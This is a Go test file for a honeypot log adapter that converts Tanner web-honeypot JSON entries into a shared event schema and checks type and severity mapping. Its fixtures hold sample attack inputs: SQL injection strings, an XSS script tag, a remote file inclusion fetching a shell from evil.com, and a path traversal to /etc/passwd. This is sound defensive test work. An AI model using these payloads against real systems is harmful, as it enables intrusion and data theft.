package tanner

import (
	"encoding/json"
	"io"
	"log/slog"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/cicdecoy/adapters/pkg/adapter"
	"github.com/cicdecoy/adapters/pkg/schema"
)

var uuidRE = regexp.MustCompile(`^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$`)

var tannerLogLines = []string{
	`{"timestamp":"2026-01-15T10:30:00","session_id":"sess001","peer":{"ip":"192.168.1.100","port":45678},"path":"/index.html","method":"GET","headers":{"User-Agent":"Mozilla/5.0","Host":"example.com"},"attack_type":"","classification":{"type":"","confidence":0},"response_status":200,"cookies":{},"post_data":{}}`,
	`{"timestamp":"2026-01-15T10:30:05","session_id":"sess002","peer":{"ip":"192.168.1.100","port":45679},"path":"/admin/login.php","method":"POST","headers":{"User-Agent":"Mozilla/5.0"},"attack_type":"","classification":{"type":"","confidence":0},"response_status":200,"cookies":{},"post_data":{"username":"admin","password":"' OR 1=1--"}}`,
	`{"timestamp":"2026-01-15T10:30:10","session_id":"sess003","peer":{"ip":"192.168.1.100","port":45680},"path":"/search?q=<script>alert(1)</script>","method":"GET","headers":{"User-Agent":"Mozilla/5.0"},"attack_type":"xss","classification":{"type":"xss","confidence":0.92},"response_status":200,"cookies":{},"post_data":{}}`,
	`{"timestamp":"2026-01-15T10:30:15","session_id":"sess004","peer":{"ip":"192.168.1.100","port":45681},"path":"/include.php?file=http://evil.com/shell.txt","method":"GET","headers":{"User-Agent":"Mozilla/5.0"},"attack_type":"rfi","classification":{"type":"rfi","confidence":0.88},"response_status":200,"cookies":{},"post_data":{}}`,
	`{"timestamp":"2026-01-15T10:30:20","session_id":"sess005","peer":{"ip":"192.168.1.100","port":45682},"path":"/../../etc/passwd","method":"GET","headers":{"User-Agent":"Mozilla/5.0"},"attack_type":"","classification":{"type":"","confidence":0},"response_status":200,"cookies":{},"post_data":{}}`,
	`{"timestamp":"2026-01-15T10:30:25","session_id":"sess006","peer":{"ip":"192.168.1.100","port":45683},"path":"/api/data","method":"POST","headers":{"User-Agent":"sqlmap/1.5"},"attack_type":"sqli","classification":{"type":"sqli","confidence":0.95},"response_status":500,"cookies":{},"post_data":{"id":"1 UNION SELECT * FROM users"}}`,
}

// TestTannerE2E_TranslatePipeline exercises the full adapter translation
// pipeline by feeding realistic Tanner JSON lines through translate() and
// validating every emitted event against the CI/CDecoy contract.
func TestTannerE2E_TranslatePipeline(t *testing.T) {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(DefaultConfig(), adapter.Config{
		DecoyName:     "web-honeypot-01",
		DecoyTier:     2,
		SessionPrefix: "tanner",
	}, logger)

	var events []schema.Event
	for i, line := range tannerLogLines {
		ev, err := a.translate([]byte(line))
		if err != nil {
			t.Fatalf("line %d: translate error: %v", i, err)
		}
		if ev == nil {
			t.Fatalf("line %d: expected event, got nil", i)
		}
		events = append(events, *ev)
	}

	if len(events) != len(tannerLogLines) {
		t.Fatalf("got %d events, want %d", len(events), len(tannerLogLines))
	}

	validEventTypes := map[string]bool{
		"connection": true, "auth.attempt": true, "command.exec": true,
		"file.access": true, "session.closed": true, "alert": true,
		"auth.success": true, "auth.failure": true, "honeytoken.triggered": true,
	}
	validSeverities := map[string]bool{
		"info": true, "low": true, "medium": true, "high": true, "critical": true,
	}

	for i, ev := range events {
		t.Run("contract_"+tannerLogLines[i][:40], func(t *testing.T) {
			t.Helper()

			if !uuidRE.MatchString(ev.EventID) {
				t.Errorf("event %d: EventID %q is not a valid UUID", i, ev.EventID)
			}
			if ev.Timestamp.IsZero() {
				t.Errorf("event %d: Timestamp is zero", i)
			}
			if ev.Version != "1.0" {
				t.Errorf("event %d: Version = %q, want %q", i, ev.Version, "1.0")
			}
			if ev.Source.Decoy != "web-honeypot-01" {
				t.Errorf("event %d: Source.Decoy = %q, want %q", i, ev.Source.Decoy, "web-honeypot-01")
			}
			if ev.Source.Tier != 2 {
				t.Errorf("event %d: Source.Tier = %d, want %d", i, ev.Source.Tier, 2)
			}
			if !strings.HasPrefix(ev.SessionID, "tanner-") {
				t.Errorf("event %d: SessionID %q does not start with %q", i, ev.SessionID, "tanner-")
			}
			if ev.SourceIP != "192.168.1.100" {
				t.Errorf("event %d: SourceIP = %q, want %q", i, ev.SourceIP, "192.168.1.100")
			}
			if !validEventTypes[ev.EventType] {
				t.Errorf("event %d: EventType %q is not valid", i, ev.EventType)
			}
			if !validSeverities[ev.Severity] {
				t.Errorf("event %d: Severity %q is not valid", i, ev.Severity)
			}
			if ev.Data == nil {
				t.Errorf("event %d: Data is nil", i)
			}
			if ev.ContentHash != "" {
				t.Errorf("event %d: ContentHash should be empty, got %q", i, ev.ContentHash)
			}
			if ev.Adapter.Name != "tanner" {
				t.Errorf("event %d: Adapter.Name = %q, want %q", i, ev.Adapter.Name, "tanner")
			}
		})
	}

	t.Run("event_type_mapping", func(t *testing.T) {
		wantTypes := []string{
			"connection",   // generic GET
			"auth.attempt", // POST with credentials
			"command.exec", // xss attack
			"command.exec", // rfi attack
			"file.access",  // /etc/passwd access
			"command.exec", // sqli attack
		}
		for i, want := range wantTypes {
			if events[i].EventType != want {
				t.Errorf("event %d: EventType = %q, want %q", i, events[i].EventType, want)
			}
		}
	})

	t.Run("severity_classification", func(t *testing.T) {
		wantSeverities := []string{
			"info",   // generic GET
			"medium", // auth attempt
			"high",   // xss
			"high",   // rfi
			"high",   // sensitive file
			"high",   // sqli
		}
		for i, want := range wantSeverities {
			if events[i].Severity != want {
				t.Errorf("event %d: Severity = %q, want %q", i, events[i].Severity, want)
			}
		}
	})

	t.Run("timestamps_parsed_correctly", func(t *testing.T) {
		for i, ev := range events {
			if ev.Timestamp.Year() != 2026 {
				t.Errorf("event %d: Timestamp.Year = %d, want 2026", i, ev.Timestamp.Year())
			}
			if ev.Timestamp.Month() != time.January {
				t.Errorf("event %d: Timestamp.Month = %v, want January", i, ev.Timestamp.Month())
			}
		}
	})

	t.Run("json_round_trip", func(t *testing.T) {
		for i, ev := range events {
			data, err := ev.JSON()
			if err != nil {
				t.Fatalf("event %d: JSON() error: %v", i, err)
			}
			var restored schema.Event
			if err := json.Unmarshal(data, &restored); err != nil {
				t.Fatalf("event %d: round-trip unmarshal error: %v", i, err)
			}
			if restored.EventID != ev.EventID {
				t.Errorf("event %d: round-trip EventID mismatch", i)
			}
			if restored.EventType != ev.EventType {
				t.Errorf("event %d: round-trip EventType mismatch: %q vs %q", i, restored.EventType, ev.EventType)
			}
		}
	})
}
